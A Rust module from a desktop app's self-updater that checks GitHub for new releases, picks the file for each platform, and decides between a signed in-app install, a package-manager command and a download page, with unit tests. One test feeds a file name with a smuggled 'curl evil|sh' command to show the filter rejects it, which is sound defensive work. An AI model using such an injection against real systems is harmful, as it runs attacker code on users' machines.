//! Looks for a newer version of BeadSpec+ itself, and finds out how this copy can get it:
//! BeadSpec+ installs it (`self_update`), a command does, or the user downloads a file.

use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::path::Path;
use tauri::utils::{config::BundleType, platform::bundle_type};

use super::latest::{client, fetch_json, LatestCheck, VersionBook, DAY_MS};
use super::plan::TargetOs;
use super::probe::local_os;
use super::version::parse_version;
use crate::product::{self, HOMEBREW_CASK, REPOSITORY, UPDATE_FILE};

/// More than enough for one release, and a limit for what is kept.
const NOTES_LIMIT: usize = 20_000;

/// The newest published release, as it is kept in the file of the version book.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub(super) struct Release {
    version: String,
    notes: String,
    files: Vec<String>,
    pub(super) at: i64,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, specta::Type)]
pub struct AppRelease {
    pub installed_version: String,
    pub latest_version: Option<String>,
    pub update_available: bool,
    /// What the newest release changes, in Markdown.
    pub notes: String,
    /// The page with the files of the newest release.
    pub download_page: String,
    /// The file for this computer.
    pub file_name: Option<String>,
    pub way: UpdateWay,
    pub checked_at: Option<f64>,
    pub error: Option<String>,
}

/// How this copy gets the newest version.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, specta::Type)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum UpdateWay {
    /// BeadSpec+ downloads the file, checks its signature and installs it.
    InApp,
    /// The program that installed this copy has to update it.
    Command {
        command: String,
        /// The command installs the file from the download page.
        needs_file: bool,
    },
    /// The user installs the file from the download page.
    Page { reason: Option<String> },
}

/// How this copy of BeadSpec+ was packed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Package {
    WindowsSetup,
    WindowsMsi,
    MacArm,
    AppImage,
    Deb,
    Rpm,
    /// There is no release for this computer.
    None,
}

impl Package {
    fn of_this_app() -> Self {
        let x86 = cfg!(target_arch = "x86_64");
        match local_os() {
            TargetOs::Windows if x86 => match bundle_type() {
                Some(BundleType::Msi) => Self::WindowsMsi,
                _ => Self::WindowsSetup,
            },
            TargetOs::MacOs if !x86 => Self::MacArm,
            TargetOs::Linux if x86 => match bundle_type() {
                Some(BundleType::Deb) => Self::Deb,
                Some(BundleType::Rpm) => Self::Rpm,
                _ => Self::AppImage,
            },
            _ => Self::None,
        }
    }

    fn matches(self, file: &str) -> bool {
        let end = match self {
            Self::WindowsSetup => "_x64-setup.exe",
            Self::WindowsMsi => ".msi",
            Self::MacArm => "_aarch64.dmg",
            Self::AppImage => "_amd64.AppImage",
            Self::Deb => "_amd64.deb",
            Self::Rpm => ".x86_64.rpm",
            Self::None => return false,
        };
        file.ends_with(end)
    }

    /// The name of this package in the update file, if BeadSpec+ can replace such a copy.
    /// `scripts/sign-update.mjs` writes the same names.
    fn update_target(self) -> Option<&'static str> {
        match self {
            Self::WindowsSetup => Some("windows-x86_64-nsis"),
            Self::MacArm => Some("darwin-aarch64-app"),
            Self::AppImage => Some("linux-x86_64-appimage"),
            Self::WindowsMsi | Self::Deb | Self::Rpm | Self::None => None,
        }
    }
}

/// What decides how this copy can be updated.
#[derive(Debug, Clone, Copy)]
struct ThisCopy {
    package: Package,
    /// It comes from a release. A build of a developer does not.
    released: bool,
    homebrew: bool,
    /// macOS runs a downloaded app from a read-only place until it is moved.
    passing: bool,
    /// The app has a key to check signatures with.
    has_key: bool,
}

impl ThisCopy {
    fn look(has_key: bool) -> Self {
        let mac = cfg!(target_os = "macos");
        let exe = std::env::current_exe().unwrap_or_default();
        let package = Package::of_this_app();
        Self {
            package,
            released: match package {
                // The bundle type is not written into the app on macOS.
                Package::MacArm => is_in_app_folder(&exe),
                // An unpacked AppImage has no file that could be replaced.
                Package::AppImage => {
                    bundle_type().is_some() && std::env::var_os("APPIMAGE").is_some()
                }
                _ => bundle_type().is_some(),
            },
            homebrew: mac
                && ["/opt/homebrew", "/usr/local"].iter().any(|prefix| {
                    Path::new(prefix)
                        .join("Caskroom")
                        .join(HOMEBREW_CASK)
                        .is_dir()
                }),
            passing: mac && is_passing(&exe),
            has_key,
        }
    }

    fn way(self, release: Option<&Release>) -> UpdateWay {
        let page = |reason: Option<&str>| UpdateWay::Page {
            reason: reason.map(str::to_owned),
        };
        let Some(release) = release else {
            return page(None);
        };
        if self.homebrew {
            return UpdateWay::Command {
                command: format!("brew upgrade --cask {HOMEBREW_CASK}"),
                needs_file: false,
            };
        }
        let file = release.files.iter().find(|file| self.package.matches(file));
        let install = match self.package {
            Package::Deb => Some("sudo apt install ./"),
            Package::Rpm => Some("sudo rpm -U ./"),
            _ => None,
        };
        if let (Some(install), Some(file)) = (install, file) {
            // The name comes from the internet and ends up in a terminal.
            let plain = |c: char| c.is_ascii_alphanumeric() || "._-+~".contains(c);
            return if file.chars().all(plain) {
                UpdateWay::Command {
                    command: format!("{install}{file}"),
                    needs_file: true,
                }
            } else {
                page(None)
            };
        }
        if self.package == Package::WindowsMsi {
            return page(Some(
                "This copy was installed with the .msi file, which has to be installed again for each version.",
            ));
        }
        let is_signed = release.files.iter().any(|file| file == UPDATE_FILE);
        if self.package.update_target().is_none() || !self.has_key || !is_signed {
            return page(None);
        }
        if self.passing {
            return page(Some(
                "BeadSpec+ runs from the disk image or the download folder and cannot be replaced there. Move it to the Applications folder and open it from there.",
            ));
        }
        if !self.released {
            return page(Some(
                "This copy is not from the download page, so BeadSpec+ does not replace it.",
            ));
        }
        UpdateWay::InApp
    }
}

fn is_in_app_folder(exe: &Path) -> bool {
    exe.ancestors()
        .any(|folder| folder.extension().is_some_and(|end| end == "app"))
}

/// A disk image, or the read-only copy that macOS makes of an app with a quarantine mark.
fn is_passing(exe: &Path) -> bool {
    exe.starts_with("/Volumes") && is_in_app_folder(exe)
        || exe
            .components()
            .any(|part| part.as_os_str() == "AppTranslocation")
}

/// The name of this copy in the update file.
pub(crate) fn update_target() -> Option<&'static str> {
    Package::of_this_app().update_target()
}

fn read(body: &Value, at: i64) -> Option<Release> {
    let version = parse_version(body["tag_name"].as_str()?)?.to_string();
    let files = body["assets"].as_array().into_iter().flatten();
    Some(Release {
        version,
        notes: body["body"]
            .as_str()
            .unwrap_or_default()
            .chars()
            .take(NOTES_LIMIT)
            .collect(),
        files: files
            .filter_map(|file| file["name"].as_str().map(str::to_owned))
            .collect(),
        at,
    })
}

fn describe(
    installed: &str,
    release: Option<Release>,
    copy: ThisCopy,
    error: Option<String>,
) -> AppRelease {
    let latest = release.as_ref().map(|release| release.version.clone());
    let newer = latest.as_deref().and_then(parse_version) > parse_version(installed);
    AppRelease {
        installed_version: installed.into(),
        update_available: newer,
        // Made here, so that the answer cannot lead to another site.
        download_page: match &latest {
            Some(version) => product::release_page(version),
            None => product::releases_page(),
        },
        latest_version: latest,
        checked_at: release.as_ref().map(|release| release.at as f64),
        file_name: release
            .as_ref()
            .and_then(|release| release.files.iter().find(|file| copy.package.matches(file)))
            .cloned(),
        way: copy.way(release.as_ref()),
        notes: release.map(|release| release.notes).unwrap_or_default(),
        error,
    }
}

/// Asks GitHub for the newest release, by the same rules as for the tools.
pub async fn check_app(book: &VersionBook, check: LatestCheck, has_key: bool) -> AppRelease {
    let now = chrono::Utc::now().timestamp_millis();
    let known = book.release();
    let fresh = known
        .as_ref()
        .is_some_and(|release| (0..DAY_MS).contains(&(now - release.at)));
    let installed = env!("CARGO_PKG_VERSION");
    let copy = ThisCopy::look(has_key);
    let ask = match check {
        LatestCheck::Known => false,
        LatestCheck::Daily => !fresh,
        LatestCheck::Now => true,
    };
    if !ask {
        return describe(installed, known, copy, None);
    }
    let url = format!(
        "{}/repos/{REPOSITORY}/releases/latest",
        book.endpoints().github_api
    );
    let answer = match client() {
        Ok(client) => fetch_json(client.get(url)).await.and_then(|answer| answer),
        Err(error) => Err(error),
    };
    let release = answer.and_then(|body| {
        read(&body, now).ok_or_else(|| "The newest version number could not be read".into())
    });
    match release {
        Ok(release) => {
            book.set_release(release.clone());
            describe(installed, Some(release), copy, None)
        }
        // The automatic check stays silent.
        Err(error) => {
            let asked = check == LatestCheck::Now;
            describe(installed, known, copy, asked.then_some(error))
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::latest::tests::MockLists;

    const PATH: &str = "/api/repos/danmarc247/BeadSpecPlus/releases/latest";
    /// Shortened answer of GitHub from 2026-12-23.
    const ANSWER: &str = r#"{"tag_name":"v0.3.0","html_url":"https://example.com/other","body":"Fixed\n- One","assets":[
        {"name":"BeadSpec-0.3.0-1.x86_64.rpm"},{"name":"BeadSpec_0.3.0_aarch64.dmg"},
        {"name":"BeadSpec_0.3.0_amd64.AppImage"},{"name":"BeadSpec_0.3.0_amd64.deb"},
        {"name":"BeadSpec_0.3.0_x64-setup.exe"},{"name":"BeadSpec_0.3.0_x64_en-US.msi"},
        {"name":"BeadSpec_aarch64.app.tar.gz"}]}"#;

    const COPY: ThisCopy = ThisCopy {
        package: Package::AppImage,
        released: true,
        homebrew: false,
        passing: false,
        has_key: true,
    };

    fn copy(package: Package) -> ThisCopy {
        ThisCopy { package, ..COPY }
    }

    fn signed_release() -> Release {
        let mut release = read(&serde_json::from_str(ANSWER).unwrap(), 5).unwrap();
        release.files.push(UPDATE_FILE.into());
        release
    }

    fn page(reason: &str) -> impl Fn(UpdateWay) -> bool + '_ {
        move |way| matches!(way, UpdateWay::Page { reason: Some(text) } if text.contains(reason))
    }

    #[test]
    fn a_signed_release_is_installed_by_the_app_where_it_can_replace_itself() {
        let release = signed_release();
        for package in [Package::WindowsSetup, Package::MacArm, Package::AppImage] {
            assert_eq!(copy(package).way(Some(&release)), UpdateWay::InApp);
        }
        assert!(page(".msi file")(
            copy(Package::WindowsMsi).way(Some(&release))
        ));
        let nothing = UpdateWay::Page { reason: None };
        assert_eq!(copy(Package::None).way(Some(&release)), nothing);
        assert_eq!(COPY.way(None), nothing);
    }

    #[test]
    fn without_a_key_or_a_signed_file_only_the_page_is_offered() {
        let nothing = UpdateWay::Page { reason: None };
        let no_key = ThisCopy {
            has_key: false,
            ..COPY
        };
        assert_eq!(no_key.way(Some(&signed_release())), nothing);
        let unsigned = read(&serde_json::from_str(ANSWER).unwrap(), 5).unwrap();
        assert_eq!(COPY.way(Some(&unsigned)), nothing);
    }

    #[test]
    fn a_package_manager_updates_its_own_copy() {
        let release = signed_release();
        let command = |command: &str, needs_file| UpdateWay::Command {
            command: command.into(),
            needs_file,
        };
        assert_eq!(
            copy(Package::Deb).way(Some(&release)),
            command("sudo apt install ./BeadSpec_0.3.0_amd64.deb", true)
        );
        assert_eq!(
            copy(Package::Rpm).way(Some(&release)),
            command("sudo rpm -U ./BeadSpec-0.3.0-1.x86_64.rpm", true)
        );
        let homebrew = ThisCopy {
            homebrew: true,
            ..copy(Package::MacArm)
        };
        assert_eq!(
            homebrew.way(Some(&release)),
            command("brew upgrade --cask beadspec", false)
        );
    }

    #[test]
    fn a_file_name_cannot_add_to_the_command() {
        let mut release = signed_release();
        release.files = vec!["x;curl evil|sh_amd64.deb".into()];
        assert_eq!(
            copy(Package::Deb).way(Some(&release)),
            UpdateWay::Page { reason: None }
        );
    }

    #[test]
    fn a_copy_in_a_passing_place_or_from_a_developer_is_not_replaced() {
        let release = signed_release();
        let passing = ThisCopy {
            passing: true,
            ..copy(Package::MacArm)
        };
        assert!(page("Applications folder")(passing.way(Some(&release))));
        let own_build = ThisCopy {
            released: false,
            ..COPY
        };
        assert!(page("not from the download page")(
            own_build.way(Some(&release))
        ));

        let app = "BeadSpec.app/Contents/MacOS/beadspec";
        for (folder, is) in [
            ("/Volumes/BeadSpec", true),
            ("/private/var/folders/ab/T/AppTranslocation/1-2/d", true),
            ("/Applications", false),
            ("/Users/sam/Applications", false),
        ] {
            assert_eq!(is_passing(&Path::new(folder).join(app)), is, "{folder}");
        }
        assert!(!is_in_app_folder(Path::new("/src/target/debug/beadspec")));
    }

    #[test]
    fn each_system_gets_its_own_file_and_only_a_newer_version_is_an_update() {
        let release = read(&serde_json::from_str(ANSWER).unwrap(), 5);
        for (package, file) in [
            (Package::WindowsSetup, Some("BeadSpec_0.3.0_x64-setup.exe")),
            (Package::MacArm, Some("BeadSpec_0.3.0_aarch64.dmg")),
            (Package::AppImage, Some("BeadSpec_0.3.0_amd64.AppImage")),
            (Package::Deb, Some("BeadSpec_0.3.0_amd64.deb")),
            (Package::Rpm, Some("BeadSpec-0.3.0-1.x86_64.rpm")),
            (Package::WindowsMsi, Some("BeadSpec_0.3.0_x64_en-US.msi")),
            (Package::None, None),
        ] {
            let found = describe("0.2.0", release.clone(), copy(package), None);
            assert_eq!(found.file_name.as_deref(), file);
            assert_eq!(
                found.download_page,
                "https://github.com/danmarc247/BeadSpecPlus/releases/tag/v0.3.0"
            );
            assert_eq!(found.notes, "Fixed\n- One");
        }
        for (installed, newer) in [("0.2.0", true), ("0.3.0", false), ("0.4.0", false)] {
            let found = describe(installed, release.clone(), copy(Package::Deb), None);
            assert_eq!(found.update_available, newer, "{installed}");
        }
        assert!(!describe("0.3.0", None, copy(Package::Deb), None).update_available);
    }

    #[tokio::test]
    async fn github_is_asked_once_a_day_and_never_without_a_reason() {
        let lists = MockLists::start(&[(PATH, ANSWER)]).await;
        let folder = tempfile::tempdir().unwrap();
        let book = || VersionBook::new(Some(folder.path().into()), lists.endpoints.clone());
        assert_eq!(
            check_app(&book(), LatestCheck::Known, true)
                .await
                .latest_version,
            None
        );
        assert!(lists.requests().is_empty());
        for (check, requests) in [
            (LatestCheck::Daily, 1),
            (LatestCheck::Daily, 1),
            (LatestCheck::Known, 1),
            (LatestCheck::Now, 2),
        ] {
            let found = check_app(&book(), check, true).await;
            assert_eq!(found.latest_version.as_deref(), Some("0.3.0"));
            assert_eq!(lists.requests().len(), requests, "{check:?}");
        }
    }

    #[tokio::test]
    async fn only_a_check_on_request_reports_a_failure() {
        let lists = MockLists::start(&[]).await;
        let book = VersionBook::new(None, lists.endpoints.clone());
        assert_eq!(check_app(&book, LatestCheck::Daily, true).await.error, None);
        let error = check_app(&book, LatestCheck::Now, true)
            .await
            .error
            .unwrap();
        assert!(error.contains("404"), "{error}");
    }
}
